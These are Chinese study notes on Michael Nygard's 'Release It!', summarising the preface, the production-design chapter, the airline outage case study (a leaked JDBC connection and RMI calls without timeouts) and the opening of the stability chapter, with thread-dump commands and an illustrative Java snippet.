---
title: "Release It! — Design and Deploy Production-Ready Software (第 2 版)"
source: "Release It!_ Design and Deploy Production-Ready Software ( PDFDrive ).pdf"
author: "Michael T. Nygard"
tags:
  - 后端开发
  - 架构
  - 稳定性
  - 生产就绪
  - 反模式
  - 复习笔记
date: 2026-09-24
type: review-note
pages: 352
status: 精读完成
rating: 核心必复习
source_chars: 805940
---

# Release It! — Design and Deploy Production-Ready Software（p1）

> [!abstract] 全书主线（一句话）
> 本书回答一个 QA 永远回答不了的问题：**“功能完成”不等于“生产就绪”**。稳定性的敌人不是单个 bug，而是**裂纹（crack）沿着紧耦合的传播链一路放大，最终把局部故障变成全局崩溃**。因此全书的骨架是四段：
> 1. **Part I 创造稳定性（ch2–ch5）**：认识 12 个**稳定性反模式**如何制造裂纹，用 12 个**稳定性模式**做“减震器”把裂纹**止住**（不是为了消灭故障，而是为了**保留部分功能**）。
> 2. **Part II 为生产而设计（ch6–ch11）**：长期驻留生产环境所需的地基——网络/主机/容器、**进程**与**配置**、**互联**（DNS / 负载均衡 / 服务发现）、**控制平面**、**安全**。
> 3. **Part III 交付系统（ch12–ch14）**：机器变多以后，如何**无停机部署**、如何做**版本管理**让上下游都不被打破。
> 4. **Part IV 解决系统性问题（ch15–ch17）**：让系统能长期成长演化的**适应性**，以及用**混沌工程**主动注入故障来锻炼系统。
> 贯穿全书的方法论：**技术与财务视角融合**——架构决策首先是**财务决策**。

> [!tip] 怎么复习这本书
> - 先看 Ch4（反模式）与 Ch5（模式）的**配对表**：几乎每条反模式都有 1~N 条对应的模式。
> - Ch2 / Ch6 / Ch12 / Ch15 是四个**真实事故案例**，是全书最有价值的部分，务必能复述“事故链条”。
> - 数字必须背：**40 个线程、120 秒 NFS/DNS 超时、$1,000,000/小时停机、768,000 愤怒用户/天、30 分钟会话超时免 Jaguar/Land Rover 罚单**这类硬数据，是面试/设计评审的弹药。

---

## 目录概览

| 篇 | 章 | 主题 | 页码 |
|---|---|---|---|
| 前言 | — | Preface：目标读者与四篇结构 | xiii |
| Part I 创造稳定性 | 1 | Living in Production | 1 |
| | 2 | 案例：让航空公司停飞的异常 | 9 |
| | 3 | Stabilize Your System | 23 |
| | 4 | **稳定性反模式**（12 个） | 31 |
| | 5 | **稳定性模式**（12 个） | 91 |
| Part II 为生产而设计 | 6 | 案例：法力无边，空间极小 | 129 |
| | 7 | Foundations | 141 |
| | 8 | Processes on Machines | 155 |
| | 9 | Interconnect | 171 |
| | 10 | Control Plane | 193 |
| | 11 | Security | 215 |
| Part III 交付系统 | 12 | 案例：等待戈多 | 237 |
| | 13 | Design for Deployment | 241 |
| | 14 | Handling Versions | 263 |
| Part IV 解决系统性问题 | 15 | 案例：被自己的客户踩踏 | 277 |
| | 16 | Adaptation | 289 |
| | 17 | Chaos Engineering | 325 |
| 附录 | — | Bibliography / Index | 337 / 339 |

> [!note] 关于页码
> 本笔记标题所带页码为**原书印刷页码**（前言为罗马数字）；语料 PDF 页标记与原书页码存在 ~2–14 页的漂移（因扫描件含图表整页），已按正文页脚逐页校正。

---

## 前言 Preface（pxiii）

> [!abstract] 前言核心
> 本书考察如何为**现实世界的泥沼**架构、设计、构建软件——尤其是**分布式系统**。软件从发布的那一刻起就处在攻击之下。

| 要点 | 具体内容 |
|---|---|
| 目标读者 | 分布式软件系统（网站、Web Service、EAI 项目）的**架构师 / 设计师 / 开发者**；特征是“系统挂了公司就亏钱”或直接由系统产生营收 |
| 残酷现实 | 尽管冗余承诺了可靠性，**分布式系统实际可用性更像 “two eights”（99%）而不是 “five nines”（99.999%）** |
| 四篇结构 | Part I 稳定性 → Part II 运维（虚拟/容器/负载均衡/服务发现） → Part III 部署与版本 → Part IV 成长演化 + **混沌工程** |
| 案例真实性 | 案例取自作者**亲身观察到的真实事故**。为保护当事公司，**改名了系统名、类名、方法名、人名**；但**保留了行业、事件顺序、故障模式、错误传播路径、结果**。的损失金额**没有夸大**——真实公司，真实钱 |

> [!warning] 前言里最容易被忽略的一句
> “ Designs appropriate for small WordPress websites fail outrageously when applied to large scale, transactional, distributed systems. ”
> **规模改变一切**：适用于小 WordPress 站点的设计，搬到大规模事务型分布式系统上会荒谬地失败。本书大量内容就是在指出这些“荒谬的失败”。

---

## Part I — Create Stability（p7）

> [!abstract] Part I 主线
> 稳定性是所有其他关切的前提。**如果系统每天都倒，没人会关心别的任何事**，短期修补与短期思维将支配一切。本部分先看一个真实宕机（Ch2），再给概念框架（Ch3：**裂纹传播** / **失效链**），然后逐个拆解 12 个**稳定性反模式**（Ch4）与 12 个**稳定性模式**（Ch5）。

---

### 第 1 章 Living in Production（p1）

> [!abstract] 本章主旨
> 绝大多数软件是**为开发实验室或 QA 部门而设计**的，目标是“通过测试”；而不是为**生产环境**而设计。**design for production** 的对标物是制造业的 **design for manufacturability（面向制造的设计）**。

#### 1.1 Aiming for the Right Target（p2）

> [!note] 核心命题
> Software design as taught today **只有一半**：它只讨论系统**应该做什么**，却从不讨论系统**不应该做什么**。而后者才是生产环境的全部：
> - 不应该 crash、不应该 hang、不应当丢数据、不应当侵犯隐私、不应当亏钱、不应当毁掉公司、不应当害死客户。

| 类比 | 内涵 |
|---|---|
| **汽车设计的 90 年代之痛** | 实验室里用 CAD 画出来的完美曲面车身，在层流风扇前闪闪发亮；设计师身处无菌环境，产出**优雅、精密、聪明、脆弱、短命**的设计 |
| **真正想要的汽车** | 由知道这些事的人设计：**机油总是晚 3000 英里才换**；轮胎在**最后 1/16 英寸胎纹**时必须和全新时一样好用；用户一定会**一手拿 Egg McMuffin、一手拿手机踩刹车** |
| **DFM（面向制造的设计）** | 制造业早年的教训：设计师把图纸“扔过墙”给制造部门，结果螺丝够不着、零件容易装混、能用标准件的地方用了定制件 → 低质量 + 高成本 |
| **DFP（面向生产的设计）** | 我们不把设计交给车间，但**我们把成品软件交给 IT 运维**。必须设计成让整个 interdependent 系统生态**低成本、高质量地运行** |

> [!note] 经典判断
> 通过 QA 说明不了未来 3–10 年的生命力。你的系统可能是软件界的 **Toyota Camry**（几千小时连续在线），也可能是 **Chevy Vega**（自家测试跑道上前端就掉下来）或 **Ford Pinto**（被以特定角度撞击时容易爆炸）。**几天甚至几周的测试无法预测未来几年。**

> [!question] 自测
> 你们的系统是为“通过 QA”设计的，还是为“生产”设计的？举出三个具体证据（如：是否有人为 key account 的慢查询设了超时？会话是否能被无损清空？）。

#### 1.2 The Scope of the Challenge（p3）

| 维度 | 过去（client/server 时代） | 现在 |
|---|---|---|
| 用户规模 | 几十到几百活跃用户，**最多几十并发** | 用户数超过整块大陆人口；首个十亿级社交网络出现，且不会是最后一个 |
| 可用性预期 | “five nines” 是大型机及其管理员的专利 | 普通商务站点也要 24×7×365 |
| 破坏方式 | 少 | **更多破坏途径 + 更恶劣环境 + 对缺陷更低的容忍度** |

> [!note] 作者的工程师式吐槽（原文矛盾/幽默，非笔误）
> “24 by 7 by 365” 这个说法一直让他别扭：作为工程师，他认为应该写成 **“24 by 365”** 或者 **“24 by 7 by 52”**（24×365 与 24×7×52 才是完整覆盖一年）。这是作者对流行口号的较真，不是原文错误。

#### 1.3 A Million Dollars Here, a Million Dollars There（p3）

> [!warning] 本节是全书的**财务论证**核心，必须能自己算一遍
> **停机成本的量级计算（原文给出的具体算式）**：
> - 假设：系统寿命 **5 年**，**每月发布一次**（作者称这已非常保守，多数公司想发得更频繁）。
> - 假设：**每次发布需要 5 分钟停机**。
> - 总停机分钟数：$5 \text{ 年} \times 12 \text{ 次/年} \times 5 \text{ 分钟} = 300 \text{ 分钟}$
> - 单位成本：**非常保守的 $3,000 / 分钟**
> - 期望损失（按货币时间价值折现后）：**约 $1,000,000**
>
> **投资决策**：投入 **$50,000** 建一套能**避免发布停机**的构建流水线与部署流程：
> $$\text{ROI} = \frac{1{,}000{,}000 - 50{,}000}{50{,}000} = 1900\% \quad (\text{原文表述为 “return 2,000 percent ROI”})$$
>
> **结论**：大多数 CFO 会很乐意批准一笔回报率 2000% 的支出；而且这还没算**提高发布频率带来的市场份额收益**。

> [!note] 核心推论
> **设计和架构决策同时是财务决策。** 任何决策都必须同时看**实现成本**和**下游成本**。
> > “ avoiding a one-time developmental cost and instead incurring a recurring operational cost makes no sense ”
> > 为了省一次性开发成本而背上**持续性运维成本**是不划算的——因为系统的绝大部分生命都在**运维中**，而非开发中。

#### 1.4 Use the Force（p4）

| 关键论点 | 展开 |
|---|---|
| **早期决策影响最大，也最难逆转** | 关于**系统边界**与**子系统分解**的早期决策，会被固化进**团队结构、资金分配、项目管理结构、甚至工时单代码（time-sheet codes）** |
| **团队分工即架构初稿** | “ Team assignments are the first draft of the architecture. ” ——**康威定律**式的表述 |
| **可怕的讽刺** | 恰恰在**团队对软件最终结构最无知的时刻**，必须做出**最难撤销**的决策。作者自称**敏捷开发**支持者（早交付、增量改进 → 软件尽早进生产，因为**生产是唯一能学到软件如何应对现实刺激的地方**） |
| **生命周期成本 vs 实现成本** | 不同方案常常**实现成本相近，但生命周期成本差异巨大**。因此必须评估每个决策对**可用性、容量、灵活性**的影响 |

#### 1.5 Pragmatic Architecture（p5）

> [!note] 两类架构师（全书最著名的二分法之一）

| | **象牙塔架构师（Ivory-Tower Architect）** | **务实架构师（Pragmatic Architect）** |
|---|---|---|
| 追求 | 更高抽象、跨平台、脱离硬件/网络/电子/光子的脏细节 | 抽象不合适就掀开盖子看、甚至扔掉它 |
| 产物形态 | 抽象到极致 → 库布里克式洁净室，墙上贴满方框与箭头 | 自己也写代码 |
| 典型指令 | “中间件必须是 JBoss，过去现在永远！”“所有 UI 用 Angular 1.0！”“一切尽在 Oracle！”“汝不可用 Ruby！” | 讨论**内存占用、CPU 需求、带宽需求、超线程与 CPU 绑定的利弊** |
| 关注点 | **终态愿景**：各部分完美适配其角色，系统不再接受任何改进 | **变化的动力学**：“怎么能在不重启全世界的前提下做部署？”“要采集哪些指标、怎么分析？”“系统哪部分最需要改进？” |
| 与团队关系 | 不听写代码的人 → **也一定不听用户**。结果是**用户看到系统崩溃反而欢呼**，因为至少可以停一会儿不用它 | 每个组件只需**对当前压力足够好**，并且**知道压力变化时该换哪一块** |

> [!tip] 复习建议
> 用这张表反查自己团队：架构产出物是“一堆框图 + 强制标准”，还是“一组关于内存/CPU/带宽/替换路径的判断”？后者才是 book 认可的。

#### 1.6 Wrapping Up（p6）

> [!note] 结论
> **软件在生产中才交付价值。** 开发项目、测试、集成、规划……**生产之前的一切都只是前奏**。
> 本书处理的是**从首次发布到持续成长演化**的全过程；第一部分先处理稳定性，从一个让航空公司停飞的软件 bug 开始。

---

### 第 2 章 Case Study: The Exception That Grounded an Airline（p9）

> [!abstract] 事故摘要（必背）
> 一个**未被捕获的 `SQLException`** → JDBC 连接泄漏 → 连接池耗尽 → 所有 EJB 线程阻塞 → **RMI 无法超时** → 调用方（自助值机亭 / IVR）线程全部阻塞 → 全美值机与电话系统停摆 **3 小时+**，实际业务影响延续到当天下午 3 点。**事故总损失数十万美元量级**。这是全书最有代表性的**稳定性反模式**连锁：**局部 bug × 无超时 × 资源池阻塞 → 全局崩溃**。

#### 2.1 背景：CF（Core Facilities）系统（p9–p10）

> [!note] 系统画像
> 航空公司正向 SOA 演进，CF 是**第一代共享服务**：给定时日期/时间/城市/机场代码/航班号（任意组合），返回航班详情列表。
> 已接入 CF 的：**自助值机亭（check-in kiosks）、电话语音菜单（IVR）、渠道伙伴应用**（为大旅游订票站生成数据 feed）。IVR 与自助值机都直接关系“把人送上飞机”。
> **未被接入的（后来救了命的）**：登机口代理（gate agent）与呼叫中心应用尚在使用旧系统切换，还未上线 CF —— 事后证明这是**万幸**。

| 硬件/软件冗余状况（作者在 postmortem 中的核查结论：**做得无可挑剔**） |
|---|
| J2EE 应用服务器**集群** + 冗余 **Oracle 9i** 数据库 |
| 数据存在**大型外置 RAID 阵列**，每天**两次异地磁带备份**；第二机箱内有**磁盘副本，保证最多 5 分钟旧** |
| **全物理机、无虚拟化** —— 原文戏称 “melted sand, spinning rust, and the operating systems” |
| Oracle 一次只跑在集群的一个节点上，由 **Veritas Cluster Server** 控制：**分配虚拟 IP（VIP）**、挂载/卸载 RAID 上的文件系统 |
| 前端是**一对冗余硬件负载均衡器**，把流量分发到应用服务器；客户端（值机亭服务器、IVR）只连**前端 VIP** |
| **所有硬件冗余**：CPU、硬盘、网卡、电源、网络交换机、**甚至风扇**；服务器还**分散在不同机架**；30 英里外有站点可接管火灾/洪水/炸弹/哥斯拉袭击 |

> [!warning] **没有任何单点故障，系统还是挂了。**
> 这是本案例最刺眼的一课：**冗余消除的是硬件单点，不是软件故障的传播路径**。所有硬件冗余都做对了，唯独没人设计**裂纹传播**的止断点。

#### 2.2 The Change Window 变更窗口（p10）

> [!info] 建议复习原书图表：第 11 页 - 图 2-1 CF 高可用架构
> 一句话概括：VIP → 冗余硬件负载均衡器 → CF App 1..n（应用服务器集群）→ CF Database 1/2（Veritas 集群 + Heartbeat + 共享 RAID 5 阵列 via SCSI）。
> **核心结论**：这是一套**教科书级、没有单点故障**的物理高可用架构；它与后面的全站崩溃形成强烈反差——**架构图的完备不等于系统的稳定**。

| 时间线（太平洋时间 PT） | 事件 |
|---|---|
| **周四 23:00** | 本地工程师团队执行**计划内的手动数据库 failover**：用 Veritas 把活动数据库从 **CF Database 1 迁到 CF Database 2** |
| Veritas 的切换能力 | **1 分钟内**完成：停 DB1 上的 Oracle → 从 RAID 卸载文件系统 → 在 DB2 上重新挂载 → 启动 Oracle → **把 VIP 重新指派给 DB2**。应用服务器**完全感知不到**（只配了 VIP） |
| 变更步骤 | DB1 → DB2（切换）→ 给 DB1 打补丁 → 核对无误 → 迁回 DB1 → 给 DB2 打同样补丁 |
| 变更期间监控 | 例行站点监控显示应用**持续可用**；**未计划停机，也没有发生停机** |
| **次日 00:30** | 团队把变更标记为 **“Completed, Success”** 并收工；本地工程师已连续工作 **22 小时**（靠 double espressos 撑着） |
| **次日 02:30** | 事故发生 |

> [!warning] 作者的时代注脚（重要）
> **那是“计划停机”还是常态的年代。现在不该这么干了。**（原文的自我更正，第 2 版立场。）

#### 2.3 The Outage 宕机（p12）

| 时间点 | 现象 |
|---|---|
| 02:30 PT | 全国**所有值机亭**在监控台上**同时变红**（红屏/停止服务） |
| 几分钟后 | **IVR 服务器也全部变红** |
| 换算 | 02:30 PT = **05:30 ET**，正是东海岸**通勤航班值机的黄金时段** |
| 响应 | 立即开 **Severity 1** 工单，把本地团队拉进电话会议 |

> [!tip] 第一原则：**恢复服务优先于调查**
> - “[Restoring service] takes precedence over investigation.” 如果能顺手收集 postmortem 数据很好——**除非那会让宕机变长**。
> - 慌乱时**即兴发挥是敌人**：团队**早就写好脚本**自动抓取所有 Java 应用的 thread dump 和数据库快照。这种**不即兴、不延长宕机、又能帮助复盘**的自动化数据采集，是完美平衡。
> - “reboot the world”（逐层重启所有服务器）几乎总是有效但**极慢**。正确做法是像医生诊断：**把症状集合起来定位单一病灶**。

> [!info] 建议复习原书图表：第 13 页 - 图 2-2 依赖关系图
> 一句话概括：值机亭集群（Kiosk West / Kiosk East）与 IVR Blade 都汇聚到 **CF**；CF 再连 **Sabre**、CCVS，并给 Travel Sites 供数据。
> **核心结论**：**CF 是值机亭与 IVR 唯一的共同依赖**——这张图直接把手指指向了 CF，是本次能快速缩小嫌疑范围的关键。**画依赖图本身就是一种故障排查基础设施。**

> [!note] 恢复过程
> 1. 站点监控没报 CF 异常：日志抓取没问题，URL 探测也没问题——**因为监控只打了一个 status 页面**，根本不能反映 CF 应用服务器的真实健康度。（团队当时就记为待办，事后补。）
> 2. 宕机逼近 **1 小时 SLA** 上限，决定逐个重启 CF 应用服务器。
> 3. **重启第一台 CF 应用服务器后，IVR 就开始恢复**；全部 CF 重启完，IVR 转绿。
> 4. 值机亭仍红。带班工程师凭直觉**重启了值机亭自己的应用服务器** —— 成功转绿。
> 5. **总耗时：3 小时多一点。**

> [!warning] 一个高频考点
> **重启 CF 能让 IVR 恢复、却不能让值机亭恢复**——因为值机亭的线程**阻塞在读 socket 上（`socketRead0`）**，即使 CF 恢复了，旧连接上的读仍可能永远等下去，或者需要更长时间才被 OS 判定为死连接。**这类“下游好了上游还没好”的现象，是缺少**超时**的典型指纹。**

#### 2.4 Consequences 后果（p14）

> [!note] “3 小时”为什么代价这么大
> | 连锁后果 | 细节 |
> |---|---|
> | 人力缺口 | 航空公司**没有配备足够用旧系统办理全部值机的登机口代理**；值机亭一挂，必须把**下班的代理叫回来** |
> | 工会加班费 | 其中有些人本周已超 **40 小时**，触发工会合同的**加班费（time and a half，1.5 倍工资）** |
> | 处理积压 | 等代理到岗，只能处理**积压**，一直清到**将近下午 3 点** |
> | 航班延误 | 早班机值机太慢，**飞机不能半空着推出廊桥**；大量旅客晚起飞或晚到达 |
> | 廊桥占用 | 因登机口仍被占用，**进港航班被迫改停其他空闲登机口**；**已值机的旅客**也被迫从原登机口狂奔到改分配的登机口 |
> | 媒体曝光 | 延误上了 **Good Morning America**（还配了滞留单身妈妈与婴儿的画面）和 **Weather Channel 的旅行提示** |
> | 高管连坐 | **FAA 的准点率报告卡**会衡量航空公司的准点起飞/到达，并统计旅客投诉；**CEO 的薪酬部分挂钩 FAA 年度报告卡** —— 原文传神一句：*“you know it’s going to be a bad day when you see the CEO stalking around the operations center to find out who cost him his vacation home in St. Thomas.”* |

> [!warning] 别被 “3 小时” 骗了
> **停机时间和业务影响时间是两回事。** 系统 3 小时恢复，但业务（旅客、机组、财务、媒体、高管奖金）的影响持续到了当天下午。做 SLA/影响评估时必须折算**尾部业务时长**。

#### 2.5 Postmortem 复盘（p14）

| 项目 | 内容 |
|---|---|
| 启动时间 | **太平洋时间上午 10:30**（宕机开始后 **8 小时**），由客户经理 Tom（化名）电话召请作者赴现场主导复盘 |
| 启动时的普遍假设 | **“肯定是因为数据库 failover。”** —— 即运维界的默认启发式：*“post hoc, ergo propter hoc”*（拉丁语，“在那之后，因此因为那”）俗称 **“you touched it last”**。这是很好的**起点**，但不一定正确 |
| 复盘要回答的 5 个问题 | ①数据库 failover 是否导致了宕机？若不是，是什么？②集群配置是否正确？③运维团队的维护操作是否正确？④如何在变成宕机**之前**检测出来？⑤**最重要的是，如何确保这永远不再发生？** |
| 复盘的另一层作用 | **政治性**：向客户证明我们重视这次事故；安抚“本地团队会粉饰事故”的疑虑（他们其实不会，但**事故后的观感管理与事故本身同等重要**） |

> [!abstract] “复盘像一场谋杀悬案”
> - **可靠线索**：事发时拷贝出来的服务器日志。
> - **不可靠线索**：**人的陈述**。目击者会**把观察与推测混在一起**，把**假设当事实**讲给你听。
> - **比谋杀更难破的地方**：**尸体没了（the body goes away）**。服务器已经重启好，**导致失败的那个状态已经不存在了**，做不了“尸检”；只剩日志文件、监控数据里可能残留的痕迹，也可能什么都没有。
> - **反掩盖手段**：拿**当前配置文件**和**事发前夜备份里的配置文件**对比 —— 备份跑在宕机之前，因此能告诉你配置有没有在事后被人改动（即是否有人在掩盖失误）。

#### 2.6 Hunting for Clues 寻找线索（p16）

> [!note] 第一站：数据库集群与 RAID 配置 —— **一无所获**
> 作者按当年“口口相传的集群故障清单”逐项排查：
> - heartbeat 不足；
> - heartbeat 走的是**承载生产流量的交换机**；
> - 服务器配成了**物理 IP 而不是 VIP**；
> - 被管理包之间存在依赖问题；
> - ……
> **结论：工程团队干得非常漂亮，教科书级作业，部分脚本几乎直接取自 Veritas 培训教材。**

> [!tip] 获取 Thread Dump 的方式（全书最实用的一节，务必照做）
> | 方式 | 操作 | 注意 |
> |---|---|---|
> | UNIX 信号 | `kill -3 18835`（SIGQUIT）；若 JVM 直接跑在 `tmux` / `screen` 里，可敲 `Ctrl-\` | 进程多数已脱离终端，所以用 `kill` |
> | Windows | 在控制台按 `Ctrl+Break` | **必须在 console**；开一个跑着该 Java 应用的命令提示符窗口；远程登录就得走 VNC / 远程桌面 |
> | JDK 工具 | `jcmd 18835 Thread.print` | 能连到 JVM 就能用；既然能用 `jcmd`，通常也能用 `jconsole` 在 GUI 里浏览线程 |

> [!warning] Thread dump 最容易踩的坑（作者明写）
> **控制台触发的 thread dump 永远输出到 stdout。** 很多现成的启动脚本**不捕获 stdout，或者把 stdout 丢到 `/dev/null`**；用 **Log4j 或 `java.util.logging` 写的日志文件里看不到 thread dump**。你可能必须**反复调整应用服务器的启动脚本**才能拿到 dump。

```text
"http-0.0.0.0-8080-Processor25" daemon prio=1 tid=0x08a593f0 \
nid=0x57ac runnable [a88f1000..a88f1ccc]
        at java.net.PlainSocketImpl.socketAccept(Native Method)
        at java.net.PlainSocketImpl.accept(PlainSocketImpl.java:353)
        - locked <0xac5d3640> (a java.net.PlainSocketImpl)
        at java.net.ServerSocket.implAccept(ServerSocket.java:448)
        at java.net.ServerSocket.accept(ServerSocket.java:419)
        at org.apache.tomcat.util.net.DefaultServerSocketFactory.\
acceptSocket(DefaultServerSocketFactory.java:60)
        at org.apache.tomcat.util.net.PoolTcpEndpoint.\
acceptSocket(PoolTcpEndpoint.java:368)
        at org.apache.tomcat.util.net.TcpWorkerThread.runIt(PoolTcpEndpoint.java:549)
        at org.apache.tomcat.util.threads.ThreadPool$ControlRunnable.\
run(ThreadPool.java:683)
        at java.lang.Thread.run(Thread.java:534)
```

> [!note] 怎么读 thread dump（作者列出的 5 类信息）
> 即便**从未见过源码**，也能推出：①用了哪些第三方库；②有哪些类型的线程池；③每个池里多少线程；④用了哪些后台处理；⑤用了什么协议（看每个线程栈里的类和方法）。
> 上例两个线程都叫 `http-0.0.0.0-8080-ProcessorN`：25 号处于 `runnable`（在 `socketAccept` 上等新连接），24 号阻塞在 `Object.wait()`（waiting on `ThreadPool$ControlRunnable`）——**明显是线程池成员**（类名 `ThreadPool$ControlRunnable` 本身就是线索）。

> [!note] 决定性发现：值机亭侧
> 值机亭应用服务器 thread dump 与现象完全吻合：
> - 为处理值机亭请求分配了 **40 个线程**；
> - **40 个全部**阻塞在 `SocketInputStream.socketRead0()`（Java socket 库内部的 native 方法）——**在读一个永远不会到来的响应**；
> - 全部调用了同一个方法：`FlightSearch.lookupByCity()`。
>
> 意外发现：栈上几帧之外出现了 **RMI 与 EJB**。CF 一直被描述为 “web service”，但把**无状态会话 Bean** 叫 web service 实在勉强。

> [!warning] **RMI 的关键缺陷（本书反复引用的核心机制）**
> 远程方法调用（RMI）为 EJB 提供 RPC；EJB 调用可跑在 **CORBA**（原文吐槽 “dead as disco”，已死）或 **RMI** 之上。
> > “ As much as RMI made cross-machine communication feel like local programming, **it can be dangerous because calls cannot be made to time out.** ”
> > RMI 让跨机器通信**感觉像本地编程**，正是这一点危险：**RMI 调用无法设置超时** → 调用方完全暴露在远端服务器的问题里。
> → 这解释了为什么值机亭 40 个线程会**永久阻塞**。

#### 2.7 The Smoking Gun 铁证（p18）

> [!note] CF 侧的 thread dump
> CF 应用服务器为 **EJB 调用和 HTTP 请求使用了两个独立的线程池**：
> - **HTTP 线程几乎全空闲** —— 所以**即使在宕机最深处，CF 仍能应答监控**。（这解释了为什么 status page 探测全绿！）
> - **EJB 线程全部被占满**，都在处理 `FlightSearch.lookupByCity()`；
> - **每台机器上每一个线程都阻塞在同一行**：**从资源池检出（check out）数据库连接**。
>
> 这仍只是间接证据 —— 但结合 3 小时前的数据库 failover，方向对了。

> [!warning] 制度性障碍
> 运维中心**没有源码控制系统的访问权限**（只有部署到生产环境的二进制）。这通常是**很好的安全预防措施**，但在此刻很不方便。由于缺乏授权途径（事故现场 blame 弥漫，**运维与开发关系比平时更紧张**，人人自危），作者做了唯一能做的事：**把生产环境的二进制拿去反编译（decompile）**。

```java
package com.example.cf.flightsearch;
...
public class FlightSearch implements SessionBean {
    private MonitoredDataSource connectionPool;

    public List lookupByCity(...) throws SQLException, RemoteException {
        Connection conn = null;
        Statement stmt = null;
        try {
            conn = connectionPool.getConnection();
            stmt = conn.createStatement();
            // Do the lookup logic
            // return a list of results
        } finally {
            if (stmt != null) {
                stmt.close();          // ← 致命点：Statement.close() 会抛 SQLException
            }
            if (conn != null) {
                conn.close();          // ← 永远不会被执行到
            }
        }
    }
}
```

> [!abstract] 失效的完整因果链（必须能默画）
> 1. **`java.sql.Statement.close()` 被 JDBC 规范允许抛出 `SQLException`**（几乎从不出异常，但**允许**）；
> 2. Oracle 驱动只在**关闭连接时遇到 `IOException`** 才抛 —— **数据库 failover 之后恰好就是这种情况**；
> 3. **failover 的本质**：VIP 从一台主机**漂移**到另一台，但**已建立的 TCP 连接状态不会随之迁移**；当 OS 与网卡驱动最终判定 TCP 连接已死时，**任何 socket 写操作都会抛 `IOException`**；
> 4. 因此**资源池里每一个在 failover 之前建立的 JDBC 连接都是一个“等待发生的事故”**；
> 5. 讽刺的是：**JDBC 连接仍然愿意创建 Statement** —— 驱动的连接对象**只检查自己的内部状态**（作者注明：这可能是**某些特定版本 Oracle JDBC 驱动的怪癖**）。所以：**能创建出一个完全不可用的 Statement 对象**；执行它会在做网络 I/O 时抛 `SQLException`；**关闭它也会抛 `SQLException`**（因为驱动会试图通知数据库服务器释放该 statement 的资源）；
> 6. 于是在 `finally` 中：`stmt.close()` 抛异常 → **`conn.close()` 永不执行** → **连接泄漏**；
> 7. **泄漏 40 次**之后连接池耗尽，**后续所有调用阻塞在 `connectionPool.getConnection()`** —— 与 thread dump 完全一致。

> [!note] 全书最有力的一句
> “The entire globe-spanning, multibillion dollar airline with its hundreds of aircraft and tens of thousands of employees was **grounded by one programmer’s error: a single uncaught SQLException**.”
> **一家横跨全球、价值数十亿美元、拥有数百架飞机与数万名员工的航空公司，被一个程序员的错误——一个未捕获的 SQLException——搞到停飞。**

> [!warning] 关键教训（不是去骂驱动）
> 即使你可以认为这是驱动的 bug（当时航空公司很多开发者就是这么指责的），**必须记住的是：JDBC 规范允许 `Statement.close()` 抛 `SQLException`，所以你的代码必须处理它。**
> **防御原则：不做游标/资源的“假设性清理”，清理路径本身也必须能失败而不泄漏。**

#### 2.8 An Ounce of Prevention? 亡羊补牢？（p20）

| 问题 | 作者的回答 |
|---|---|
| “这种事绝不能再发生”（常见反应：运维经理学着赫鲁晓夫敲鞋）能实现吗？ | **不可能。** Bugs will happen。**它们无法被消灭，只能被“存活”。** |
| code review 能发现吗？ | **只有当 reviewer 恰好知道 Oracle JDBC 驱动的内部实现**，或者 review 团队**愿意在每个方法上花数小时**。不现实。 |
| 更多测试能发现吗？ | **也许。** 确定问题后，团队在压力测试环境里**确实复现了同样的错误**；但**常规测试没能让这个方法被调用足够多次**来暴露它。**一旦你知道往哪里看，造一个能发现它的测试就很简单。** |
| **真正该问的问题是什么？** | 不是“怎么防住这个 bug”，而是 **“How do we prevent bugs in one system from affecting everything else?” —— 如何防止一个系统里的 bug 影响所有其他系统？** |

> [!abstract] 本章最后一个、也是最重要的转折
> 今天每个企业内部都是一个**互联互依赖的系统网**。它们**不可以——必须不可以——允许一个 bug 引发连锁失效**。
> 所以真正要学的是 Ch5 那些**能阻止问题扩散的设计模式**：重点**不在于消灭 bug**，而在于**阻止裂纹传播**。

---

### 第 3 章 Stabilize Your System（p23）

> [!abstract] 本章主旨
> 企业软件必须**犬儒（cynical）**：时刻预期坏事发生，事到临头不惊讶；甚至**不信任自己**，在内部竖起屏障防止自身故障；**拒绝与其他系统过分亲密**。
> **CF 项目不够犬儒** —— 团队被新技术与先进架构的兴奋裹挟，满口“杠杆”与“协同”，被美元符号晃花了眼，**没看到停车标志**。

#### 3.1 Defining Stability（p24）

> [!note] 稳定性的代价：三组真实数字
> | 损失类型 | 数据 |
> |---|---|
> | 直接损失（案例零售商） | **$1,000,000 / 小时停机**（且是**淡季**！）；交易系统**一笔未成交的交易**就能亏掉这么多 |
> | 用户流失折算（行业数据） | 在线零售商**获取一个客户最高 $150**；假设 **5,000 unique visitors/小时**，其中 **10% 永久流失** → $150 \times 5000 \times 10\% = \mathbf{\$75{,}000}$ 的营销费用打水漂 |
> | 品牌/声誉 | 看不见但同样痛：一次假日季运维事故被 **Bloomberg Businessweek** 报道，数百万美元塑造的“在线客服”形象几个小时就被**一批坏硬盘**抵消 |

> [!tip] 反直觉的好消息
> **好的稳定性不一定更贵。** 在架构、设计甚至底层实现中存在大量**高杠杆决策点**；面对同一个决策点，两条路径都能满足功能需求（都 aimed at QA），但一条会**每年带来数小时停机**，另一条不会。**令人惊讶的是：高稳定设计的实现成本通常与不稳定设计相同。** 差别只在**是否想过**。

##### 术语定义（务必精确）

| 术语 | 定义 |
|---|---|
| **transaction（事务）** | 系统处理的**抽象工作单元**。**不等于数据库事务** —— 一个工作单元可能横跨多个数据库事务。电商场景：“客户下单”就是一个 transaction，它跨越多个页面，还包含**信用卡验证**等外部集成 |
| **dedicated system** | 只处理一种 transaction 的系统 |
| **mixed workload** | 系统处理多种 transaction 类型的组合 |
| **system** | 为用户处理事务所必需的**硬件、应用与服务的完整互依赖集合**。小到一个应用，大到多层网络 |
| **robust system（鲁棒系统）** | 即使受到**瞬时冲击（transient impulse）**、**持续压力（persistent stress）**或**组件失效**扰乱，仍持续处理事务。这是“稳定性”的真正含义：**不是服务器活着，而是用户还能干活** |

> [!note] impulse 与 stress（借自机械工程）
> - **impulse（冲击）**：给系统的**快速重击**（被锤子敲一下）。→ 例子：一条 PS6 产品详情页的谣言引发 flash mob；**一万条新会话在 1 分钟内同时抵达**；某名人的一条 tweet；**11 月 21 日午夜把 1200 万条消息倒进队列**。——这些能在**一眨眼的工夫**让系统断裂。
> - **stress（压力）**：**长时间施加的力**。→ 例子：信用卡处理方容量不足，给你慢响应。
